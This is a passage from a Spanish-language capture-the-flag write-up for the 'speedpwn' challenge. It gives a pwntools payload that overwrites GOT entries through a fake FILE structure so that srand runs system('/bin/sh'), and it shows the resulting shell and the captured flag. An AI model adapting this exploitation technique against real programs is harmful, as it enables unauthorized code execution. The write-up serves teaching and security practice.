0x7f3bdcfd2e00 <__isoc99_scanf>

getc | Not found | 
0x000000404040
 | 
0x7f3bdd001f60 <getc>

rand | Not found | 
0x000000404048
 | 
0x7f3bdcfbd090 <rand>
```

Y este fue el payload que funcionó:

```
payload
 
=
 
p64
(
0x
404088
) 
+
 
p64
(
glibc
.
sym
.__stack_chk_fail) 
+
 \

 
p64
(
glibc
.
sym
.printf) 
+
 
p64
(
glibc
.
sym
.system) 
+
 \

 
p64
(
glibc
.
sym
.setvbuf) 
+
 
p64
(
glibc
.
sym
.fopen) 
+
 \

 
p64
(
glibc
.
sym
.scanf) 
+
 
p64
(
glibc
.
sym
.getc) 
+
 \

 
p64
(
glibc
.
sym
.rand) 
+
 
p64
(
0
) 
+
 \

 
p64
(
0
) 
+
 
p64
(
glibc
.
sym
.
_IO_2_1_stdout_
) 
+
 \

 
p64
(
0
) 
+
 
p64
(
glibc
.
sym
.
_IO_2_1_stdin_
) 
+
 \

 
p64
(
0
) 
+
 
p64
(
0
) 
+
 \

 
b
'/bin/sh
\0
'
```

Básicamente, seed contendrá 0x404088 , y en 0x404088 encontraremos "/bin/sh\0" . Además, la entrada de la GOT para srand será system . El resto están intactas, excepto por fread (puesta a 0x404088 , pero no importa).

Este payload se envía cuando fread utiliza nuestra estructura FILE falsa, ya que fp->_fileno se pone a 0 ( stdin ):

```
io
.
sendlineafter
(
b
'> '
, 
b
'r'
)

io
.
recvuntil
(
b
'Bot reseeded!
\n
'
)

io
.
send
(
payload
)

io
.
interactive
()
```

Justo después de enviar el payload , fread modificará la GOT y la función reseed ejecutará system("/bin/sh") después, entonces tendremos una shell :

```
$
 
python3
 
solve.py

[
*
] './chall'
 Arch: amd64-64-little
 RELRO: 
Partial RELRO

 Stack: 
Canary found

 NX: 
NX enabled

 PIE: 
No PIE (0x3ff000)

 RUNPATH: 
b'.'

 SHSTK: 
Enabled

 IBT: 
Enabled

 Stripped: 
No

[
+
] Starting local process './chall': pid 2217831
[
+
] Glibc base address: 0x7f863880f000
[
+
] Writing FILE struct: Done
[
*
] Switching to interactive mode

$
 whoami
rocky
```

## Flag

Ahora lo lanzamos en la instancia remota:

```
$
 
python3
 
solve.py
 speedpwn.chals.sekai.team 1337
[
*
] './chall'
 Arch: amd64-64-little
 RELRO: 
Partial RELRO

 Stack: 
Canary found

 NX: 
NX enabled

 PIE: 
No PIE (0x3ff000)

 RUNPATH: 
b'.'

 SHSTK: 
Enabled

 IBT: 
Enabled

 Stripped: 
No

[
+
] Opening connection to speedpwn.chals.sekai.team on port 1337: Done
[
+
] Glibc base address: 0x7f08c3fc2000
[
+
] Writing FILE struct: Done
[
*
] Switching to interactive mode

$
 ls
chall
flag.txt
ld-2.39.so
libc-2.39.so

$
 cat flag.txt
SEKAI{congratz_you_beat_the_bot_and_hopefully_got_the_bounty!_1dee87}
```

El exploit completa se puede encontrar aquí: solve.py .
